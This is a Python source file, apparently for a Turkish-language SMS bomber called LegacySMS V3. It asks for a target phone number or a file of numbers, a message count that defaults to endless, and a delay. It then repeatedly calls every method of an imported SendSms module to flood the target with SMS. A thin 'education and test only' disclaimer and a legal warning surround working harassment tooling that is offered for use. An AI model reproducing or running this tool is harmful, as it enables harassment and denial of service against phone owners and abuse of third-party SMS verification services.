from colorama import Fore, Style
from time import sleep
from os import system
from sms_api import SendSms
import threading

# --- Başlangıç Bilgilendirme Ekranı ---
system("cls||clear")
print(Fore.LIGHTGREEN_EX + """                   
**************************************************
*            LegacySMS V3 - 2026/2027            *
*  Bu program tamamen eğitim ve test amaçlıdır.  *
*      Tüm sorumluluklar kullanıcıya aittir.     *
*    Program 10 saniye sonra başlayacaktır...    *
**************************************************
""" + Style.RESET_ALL)

# 10 saniyelik geri sayım
for i in range(10, 0, -1):
    print(Fore.LIGHTGREEN_EX + f"\rBaşlıyor: {i} saniye ", end="")
    sleep(1)
print("\n")

servisler_sms = []
for attribute in dir(SendSms):
    attribute_value = getattr(SendSms, attribute)
    if callable(attribute_value):
        if attribute.startswith('__') == False:
            servisler_sms.append(attribute)

# Bu Tool https://github.com/s4m3dnotfound/LegacySMS Adresine Aittir...

# İlk görseldeki ASCII art ve dikey renk geçişi
logo_lines = [
    r"██                                        ██▀▀██ █▄  ▄█ ██▀▀██",
    r"▓▓     ██▀▀██ ██▀▀██ ██▀▀██ ██▀▀██ ██  ██ ▓▓▄▄▄  ▓▓▌▐▓▓ ▓▓▄▄▄ ",
    r"▒▒     ▓▓  ▓▓ ▓▓ ▄▄   ▄▄▄▓▓ ▓▓  ▓▓ ▓▓  ▓▓    ▐▒▌ ▒▒▒▒▒▒    ▐▒▌",
    r"░░     ▒▒  ▒▒ ▒▒ ▐▒▌ ▐▒▌ ▒▒ ▒▒     ▒▒  ▒▒ ░░  ░░ ░░▐▌░░ ░░  ░░",
    r"▄▄     ▀▀  ▀▀ ▀▀  ▀▀ ▀▀  ▀▀ ▀▀     ▀▀  ▀▀ ▄▄  ▄▄ ▄▄  ▄▄ ▄▄  ▄▄",
    r"░░     ░░  ░░ ░░  ░░ ░░  ░░ ░░     ░░  ░░ ░░  ░░ ░░  ░░ ░░  ░░",
    r"▒▒     ▒▒ ▐▒▌ ▒▒  ▒▒ ▒▒  ▒▒ ▒▒     ▐▒▌ ▒▒ ▒▒  ▒▒ ▒▒  ▒▒ ▒▒  ▒▒",
    r"▓▓  ▄▄ ▓▓▀▀   ▓▓  ▓▓ ▓▓  ▓▓ ▓▓       ▀▀▓▓ ▓▓  ▓▓ ▓▓  ▓▓ ▓▓  ▓▓",
    r"██████ ██▄▄██ ▐█████ ██████ ██▄▄██ ██▄▄██ ██████ ██  ██ ██████",
]

logo_palette = [
    (215, 255, 215),  # 1. satır: üst açık/parlak ton
    (115, 255, 115),  # 2. satır: canlı fıstık/neon yeşil
    (45, 215, 65),    # 3. satır: parlak yeşil
    (25, 165, 45),    # 4. satır: orta yeşil
    (18, 130, 32),    # 5. satır: orta-koyu yeşil
    (35, 185, 55),    # 6. satır: canlanan yeşil
    (95, 240, 100),   # 7. satır: açık yeşil
    (185, 255, 185),  # 8. satır: alt açık ton
    (105, 255, 105),  # 9. satır: taban canlı yeşil
]

colored_logo = "\n".join(
    f"\033[38;2;{r};{g};{b}m{line}"
    for line, (r, g, b) in zip(logo_lines, logo_palette)
)

# Yasal bilgilendirme başlık ASCII artı (ilk görseldeki renk tonları ve geçişiyle birebir)
yasal_logo_lines = [
    r"██  ██      ██  ██      ██▀▀██      ██▀▀██      ██",
    r"▓▓  ▓▓      ▓▓  ▓▓       ▄▄▄▓▓      ▓▓  ▓▓      ▓▓",
    r"▒▒  ▒▒      ▒▒  ▒▒      ▐▒▌ ▒▒      ▒▒  ▒▒      ▒▒",
    r"░░  ░░      ░░  ░░      ░░  ░░      ░░  ░░      ░░",
    r"▄▄  ▄▄      ▄▄  ▄▄      ▄▄  ▄▄      ▄▄  ▄▄      ▄▄",
    r"░░  ░░      ░░  ░░      ░░  ░░      ░░  ░░      ░░",
    r"▒▒  ▒▒      ▐▒▌ ▒▒      ▒▒  ▒▒      ▒▒ ▐▒▌      ▒▒",
    r"▓▓  ▓▓        ▀▀▓▓      ▓▓  ▓▓      ▓▓▀▀▓▄      ▓▓",
    r"██████      ██▄▄██      ██████      ██  ██      ██",
]

colored_yasal_logo = "\n".join(
    f"\033[38;2;{r};{g};{b}m{line}"
    for line, (r, g, b) in zip(yasal_logo_lines, logo_palette)
)

YASAL_BILGILENDIRME = """Ülkenizin yasaları çerçevesinde, bu tür bir uygulamanın kullanımı ciddi yasal sonuçlara yol açabilir.
Türkiye Cumhuriyeti Anayasası, 5651 sayılı İnternet Kanunu, Türk Ceza Kanunu’nun 243. ve 244. maddeleri ve ilgili diğer düzenlemeler, bu tip eylemleri “bilişim sistemine hukuka aykırı müdahale” olarak değerlendirebilir.
Bu eylemler sonucunda ağır para cezaları ve hapis cezaları uygulanabilir."""


def sms_gonder_akisi():
    system("cls||clear")
    print(Fore.LIGHTWHITE_EX + "SMS'lerin gönderileceği numarayı yazınız(başına '0' eklemeden): "+ Fore.LIGHTGREEN_EX, end="")
    tel_no = input()
    tel_liste = []
    if tel_no == "":
        system("cls||clear")
        print(Fore.LIGHTWHITE_EX + "Numarayı Yazmadan Neden 'enter' Tuşuna Bastın Mal Mısın?: "+ Fore.LIGHTGREEN_EX, end="")
        dizin = input()
        try:
            with open(dizin, "r", encoding="utf-8") as f:
                for i in f.read().strip().split("\n"):
                    if len(i) == 10:
                        tel_liste.append(i)
            sonsuz = ""
        except FileNotFoundError:
            system("cls||clear")
            print(Fore.LIGHTRED_EX + "Kafana Sıçayım O Zaman.")
            sleep(3)
            return
    else:
        try:
            int(tel_no)
            if len(tel_no) != 10:
                raise ValueError
            tel_liste.append(tel_no)
            sonsuz = "(Sonsuz ise 'enter' tuşuna basınız)"
        except ValueError:
            system("cls||clear")
            print(Fore.LIGHTRED_EX + "Geçersiz telefon numarası girdiniz. Lütfen tekrar dene.")
            sleep(3)
            return
    system("cls||clear")
    try:
        print(Fore.LIGHTWHITE_EX + "yazdığın numarayı onaylamak için 'enter' tuşuna bas: "+ Fore.LIGHTGREEN_EX, end="")
        mail = input()
        if ("@" not in mail or ".com" not in mail) and mail != "":
            raise
    except:
        system("cls||clear")
        print(Fore.LIGHTRED_EX + "Sadece 'enter' Tuşuns Basman Gerek.")
        sleep(3)
        return
    system("cls||clear")
    try:
        print(Fore.LIGHTWHITE_EX + f"Kaç adet SMS göndermek istiyorsun? [sonsuz göndermek için 'enter'e bas.]: "+ Fore.LIGHTGREEN_EX, end="")
        kere = input()
        if kere:
            kere = int(kere)
        else:
            kere = None
    except ValueError:
        system("cls||clear")
        print(Fore.LIGHTRED_EX + "Hatalı işlem. Lütfen Tekrar dene.")
        sleep(3)
        return
    system("cls||clear")
    try:
        print(Fore.LIGHTWHITE_EX + "SMS'ler kaç saniye aralıkla gönderilsin? [Aralıksız göndermek için '0' yaz]: "+ Fore.LIGHTGREEN_EX, end="")
        aralik = int(input())
    except ValueError:
        system("cls||clear")
        print(Fore.LIGHTRED_EX + "Hatalı işlem. Lütfen Tekrar dene.")
        sleep(3)
        return
    system("cls||clear")
    if kere is None:
        sms = SendSms(tel_no, mail)
        while True:
            for attribute in dir(SendSms):
                attribute_value = getattr(SendSms, attribute)
                if callable(attribute_value):
                    if attribute.startswith('__') == False:
                        exec("sms."+attribute+"()")
                        sleep(aralik)
    for i in tel_liste:
        sms = SendSms(i, mail)
        if isinstance(kere, int):
            while sms.adet < kere:
                for attribute in dir(SendSms):
                    attribute_value = getattr(SendSms, attribute)
                    if callable(attribute_value):
                        if attribute.startswith('__') == False:
                            if sms.adet == kere:
                                break
                            exec("sms."+attribute+"()")
                            sleep(aralik)
    print(Fore.LIGHTRED_EX + "\n(SMS'ler bazen eksik gönderilebilir.)")
    print(Fore.LIGHTRED_EX + "Ana ekrana dönmek için 'Enter' tuşuna bas")
    input()


while 1:
    system("cls||clear")

    # ASCII logo (ilk görseldeki yapı ve renkle)
    print(colored_logo + Style.RESET_ALL)
    print()

    # Alt metin, tek satır, renkler ayrı
    print(
        f"{Fore.LIGHTGREEN_EX}UYARI: Tamamen Eğitim Ve Test Amaçlıdır.{Style.RESET_ALL}    "
        f"{Fore.LIGHTBLUE_EX}Geliştirici: {Style.RESET_ALL}s4m3dnotfound    "
        f"{Fore.LIGHTRED_EX}Güncel Sürüm:{Style.RESET_ALL} LegacySMS-V3"
    )

    print()

    try:
        menu = (input(Fore.LIGHTWHITE_EX + " 1- SMS Gönder\n\n 2- Yasal Bilgilendirme\n\n 3- Çıkış\n\n" + Fore.LIGHTGREEN_EX + " Seçim: "))
        if menu == "":
            continue
        menu = int(menu)
    except ValueError:
        system("cls||clear")
        print(Fore.LIGHTRED_EX + "Hatalı işlem. Lütfen Tekrar dene.")
        sleep(3)
        continue
    if menu == 1:
        sms_gonder_akisi()
    elif menu == 2:
        while True:
            system("cls||clear")
            print(colored_yasal_logo + Style.RESET_ALL)
            print()
            print(Fore.LIGHTGREEN_EX + YASAL_BILGILENDIRME + Style.RESET_ALL)
            print()
            try:
                alt_secim = input(
                    Fore.LIGHTWHITE_EX + " 1- Kullanmaya başla\n\n 2- Çıkış\n\n" +
                    Fore.LIGHTGREEN_EX + " Seçim: "
                )
                if alt_secim == "":
                    continue
                alt_secim = int(alt_secim)
            except ValueError:
                system("cls||clear")
                print(Fore.LIGHTRED_EX + "Hatalı işlem. Lütfen Tekrar dene.")
                sleep(2)
                continue

            if alt_secim == 1:
                sms_gonder_akisi()
                break
            elif alt_secim == 2:
                system("cls||clear")
                print(Fore.LIGHTRED_EX + "Çıkış yapılıyor...")
                raise SystemExit
            else:
                system("cls||clear")
                print(Fore.LIGHTRED_EX + "Geçersiz seçim. Lütfen 1 veya 2 gir.")
                sleep(2)
    elif menu == 3:
        system("cls||clear")
        print(Fore.LIGHTRED_EX + "Çıkış yapılıyor...")
        break

#Bu Tool https://github.com/s4m3dnotfound/LegacySMS Adresine Aittir...
